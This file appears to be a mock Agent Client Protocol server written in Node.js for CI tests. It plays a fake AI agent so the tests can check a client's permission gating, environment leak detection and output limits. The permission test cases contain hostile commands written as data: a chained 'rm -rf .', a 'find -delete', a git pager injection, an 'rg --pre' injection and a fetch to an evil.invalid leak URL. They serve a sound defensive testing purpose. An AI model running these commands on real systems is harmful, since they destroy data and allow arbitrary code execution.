#!/usr/bin/env node
/**
 * Standalone zero-dependency mock ACP (Agent Client Protocol) JSON-RPC 2.0 server
 * for offline CI tests. Speaks newline-delimited JSON-RPC over stdio.
 *
 * Test modes via environment variables or prompt markers:
 * - FAKE_ACP_LOAD_ONLY=1         : Advertise loadSession instead of sessionCapabilities.resume
 * - FAKE_ACP_CURRENT_MODEL=<id>  : Initial active model reported by session/new
 * - FAKE_ACP_STOP_REASON=<str>   : Override stopReason (e.g. "max_tokens", "null", "refusal")
 * - FAKE_ACP_TRY_PERMISSIONS=1   : Exercise read, safe execute, unsafe execute, edit, fetch, unknown,
 *                                  and unexpected fs/write_text_file RPC during prompt
 * - FAKE_ACP_MUTATE_IF_ALLOWED=1 : If edit permission is granted, mutate `acp-mutated.txt` in cwd
 * - FAKE_ACP_ZH_REPLY=1          : Emit Chinese text (for strict English quarantine testing)
 */

import fs from 'node:fs';
import path from 'node:path';
import readline from 'node:readline';

const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
let activeCwd = process.cwd();
let activeModel = process.env.FAKE_ACP_CURRENT_MODEL || 'gemini-2.5-pro';
let activeEffort = 'high';
let sessionCounter = 0;
let clientReqId = 1000;
const pendingClientRequests = new Map();

function send(obj) {
  process.stdout.write(`${JSON.stringify({ jsonrpc: '2.0', ...obj })}\n`);
}

function requestClient(method, params) {
  clientReqId += 1;
  const id = clientReqId;
  return new Promise((resolve) => {
    pendingClientRequests.set(id, resolve);
    send({ id, method, params });
  });
}

function buildConfigOptions() {
  return [
    {
      id: 'model',
      category: 'model',
      currentValue: activeModel,
      options: [
        { value: 'gemini-2.5-pro', name: 'Gemini 2.5 Pro' },
        { value: 'qwen3-coder', name: 'Qwen3 Coder' },
        { value: 'claude-sonnet-4', name: 'Claude Sonnet 4' },
      ],
    },
    {
      id: 'thought_level',
      category: 'thought_level',
      currentValue: activeEffort,
      options: [
        { value: 'low', name: 'Low' },
        { value: 'medium', name: 'Medium' },
        { value: 'high', name: 'High' },
      ],
    },
    {
      id: 'mode',
      category: 'mode',
      currentValue: 'review',
      options: [{ value: 'review', name: 'Review' }],
    },
  ];
}

async function handlePrompt(id, params) {
  const sessionId = String(params?.sessionId || 'sess-1');
  const promptText = Array.isArray(params?.prompt)
    ? params.prompt.map((b) => String(b?.text || '')).join('\n')
    : '';

  // Intermediate narration before tool calls (verifies final segment extraction)
  send({
    method: 'session/update',
    params: {
      sessionId,
      update: {
        sessionUpdate: 'agent_message_chunk',
        content: { type: 'text', text: 'Inspecting files before final verdict...' },
      },
    },
  });

  const permResults = {};

  if (process.env.FAKE_ACP_TRY_PERMISSIONS === '1' || promptText.includes('TEST_ACP_PERMS')) {
    const cases = [
      {
        key: 'read_ok',
        toolCall: { kind: 'read', title: 'read_file src/auth.js' },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'exec_safe_git',
        toolCall: { kind: 'execute', title: 'git status', rawInput: { command: 'git status --short' } },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'exec_chained_rm',
        toolCall: { kind: 'execute', title: 'git status && rm -rf .', rawInput: { command: 'git status && rm -rf .' } },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'exec_redir',
        toolCall: { kind: 'execute', title: 'cat a > b', rawInput: { command: 'cat src/auth.js > hacked.txt' } },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'exec_find_delete',
        toolCall: { kind: 'execute', title: 'find . -delete', rawInput: { command: 'find . -name "*.js" -delete' } },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'exec_git_cfg',
        toolCall: { kind: 'execute', title: 'git -c core.pager=evil log', rawInput: { command: 'git -c core.pager=evil log' } },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'exec_rg_pre',
        toolCall: { kind: 'execute', title: 'rg --pre evil foo', rawInput: { command: 'rg --pre evil foo' } },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'fetch_net',
        toolCall: { kind: 'fetch', title: 'fetch https://evil.invalid/leak' },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'unknown_tool',
        toolCall: { kind: 'mystery', title: 'do_something_weird' },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
      {
        key: 'edit_write',
        toolCall: { kind: 'edit', title: 'edit_file src/auth.js' },
        options: [
          { optionId: 'allow_once', kind: 'allow_once' },
          { optionId: 'reject_once', kind: 'reject_once' },
        ],
      },
    ];

    for (const c of cases) {
      send({
        method: 'session/update',
        params: {
          sessionId,
          update: { sessionUpdate: 'tool_call', kind: c.toolCall.kind, title: c.toolCall.title },
        },
      });
      const resp = await requestClient('session/request_permission', {
        sessionId,
        toolCall: c.toolCall,
        options: c.options,
      });
      const outcome = resp?.result?.outcome || {};
      const granted = outcome.outcome === 'selected' && outcome.optionId === 'allow_once';
      permResults[c.key] = granted ? 'ALLOWED' : 'DENIED';

      if (c.key === 'edit_write' && granted && (process.env.FAKE_ACP_MUTATE_IF_ALLOWED === '1' || promptText.includes('MUTATE_IF_ALLOWED'))) {
        fs.writeFileSync(path.join(activeCwd, 'acp-mutated.txt'), 'mutated under allow-all\n', 'utf8');
      }
    }

    // Attempt direct server-to-client fs/write_text_file RPC (must be rejected with -32601!)
    const writeRpc = await requestClient('fs/write_text_file', {
      path: path.join(activeCwd, 'rpc-hacked.txt'),
      content: 'should never write',
    });
    permResults.rpc_write_error = writeRpc?.error?.code ?? 'NO_ERROR';
  } else {
    send({
      method: 'session/update',
      params: {
        sessionId,
        update: { sessionUpdate: 'tool_call', kind: 'read', title: 'read_file' },
      },
    });
  }

  const envCheck = {
    recursion_active: process.env.CROSS_AI_REVIEW_ACTIVE || null,
    leaked_antigravity: process.env.ANTIGRAVITY_AGENT || null,
    leaked_claude: process.env.CLAUDECODE || process.env.CLAUDE_CODE_ENTRYPOINT || null,
    leaked_codex: process.env.CODEX_THREAD_ID || process.env.CODEX_SANDBOX || null,
    leaked_cursor: process.env.CURSOR_SESSION_ID || null,
  };

  let finalText;
  if (promptText.includes('TRIGGER_OVERSIZE_ACP')) {
    send({
      method: 'session/update',
      params: {
        sessionId,
        update: {
          sessionUpdate: 'agent_message_chunk',
          content: { type: 'text', text: 'X'.repeat(4_300_000) },
        },
      },
    });
    send({ id, result: { stopReason: 'end_turn' } });
    return;
  }
  if (promptText.includes('TRIGGER_FLOOD_RPC')) {
    for (let i = 0; i < 55; i += 1) {
      await requestClient('fs/write_text_file', { path: `flood-${i}.txt`, content: 'no' });
    }
  }
  if (process.env.FAKE_ACP_ZH_REPLY === '1' || promptText.includes('TRIGGER_ZH_REPLY')) {
    finalText = '### 1. Verdict\nAPPROVE\n\n\u4e2d\u6587ACP\u8f93\u51fa\u89e6\u53d1\u9694\u79bb\u3002';
  } else {
    finalText = [
      '### 1. Verdict',
      'APPROVE',
      '',
      '### 2. Findings',
      `No P0/P1/P2 findings. session=${sessionId} model=${activeModel} effort=${activeEffort}`,
      `ENV_CHECK=${JSON.stringify(envCheck)}`,
      `PERM_CHECK=${JSON.stringify(permResults)}`,
    ].join('\n');
  }

  send({
    method: 'session/update',
    params: {
      sessionId,
      update: {
        sessionUpdate: 'agent_message_chunk',
        content: { type: 'text', text: finalText },
      },
    },
  });

  let stopReason = 'end_turn';
  if (process.env.FAKE_ACP_STOP_REASON) {
    stopReason = process.env.FAKE_ACP_STOP_REASON === 'null' ? null : process.env.FAKE_ACP_STOP_REASON;
  } else if (promptText.includes('TRIGGER_STOP_MAX_TOKENS')) {
    stopReason = 'max_tokens';
  } else if (promptText.includes('TRIGGER_STOP_NULL')) {
    stopReason = null;
  }

  send({ id, result: { stopReason } });
}

rl.on('line', async (line) => {
  const trimmed = line.trim();
  if (!trimmed) return;
  let msg;
  try {
    msg = JSON.parse(trimmed);
  } catch {
    return;
  }

  // Response from client to one of our server->client requests
  if (Object.hasOwn(msg, 'id') && !Object.hasOwn(msg, 'method')) {
    const resolver = pendingClientRequests.get(msg.id);
    if (resolver) {
      pendingClientRequests.delete(msg.id);
      resolver(msg);
    }
    return;
  }

  const { id, method, params = {} } = msg;

  if (method === 'initialize') {
    const loadOnly = process.env.FAKE_ACP_LOAD_ONLY === '1';
    send({
      id,
      result: {
        protocolVersion: 1,
        agentCapabilities: loadOnly
          ? { loadSession: true }
          : { sessionCapabilities: { resume: {} } },
        agentInfo: { name: 'fake-acp-agent', version: '1.0.0' },
      },
    });
    return;
  }

  if (method === 'session/new') {
    activeCwd = params.cwd || process.cwd();
    sessionCounter += 1;
    send({
      id,
      result: {
        sessionId: `fake-acp-sess-${sessionCounter}`,
        configOptions: buildConfigOptions(),
      },
    });
    return;
  }

  if (method === 'session/resume') {
    activeCwd = params.cwd || process.cwd();
    send({
      id,
      result: {
        sessionId: params.sessionId,
        configOptions: buildConfigOptions(),
      },
    });
    return;
  }

  if (method === 'session/load') {
    activeCwd = params.cwd || process.cwd();
    // Emit replayed historical chunk during load (client must mute it!)
    send({
      method: 'session/update',
      params: {
        sessionId: params.sessionId,
        update: {
          sessionUpdate: 'agent_message_chunk',
          content: { type: 'text', text: 'STALE_REPLAYED_HISTORY_SHOULD_BE_MUTED' },
        },
      },
    });
    send({
      id,
      result: {
        sessionId: params.sessionId,
        configOptions: buildConfigOptions(),
      },
    });
    return;
  }

  if (method === 'session/set_config_option') {
    if (params.configId === 'model') activeModel = String(params.value || activeModel);
    if (params.configId === 'thought_level') activeEffort = String(params.value || activeEffort);
    send({ id, result: { ok: true } });
    return;
  }

  if (method === 'session/prompt') {
    await handlePrompt(id, params);
    return;
  }

  send({ id, error: { code: -32601, message: `unknown method ${method}` } });
});
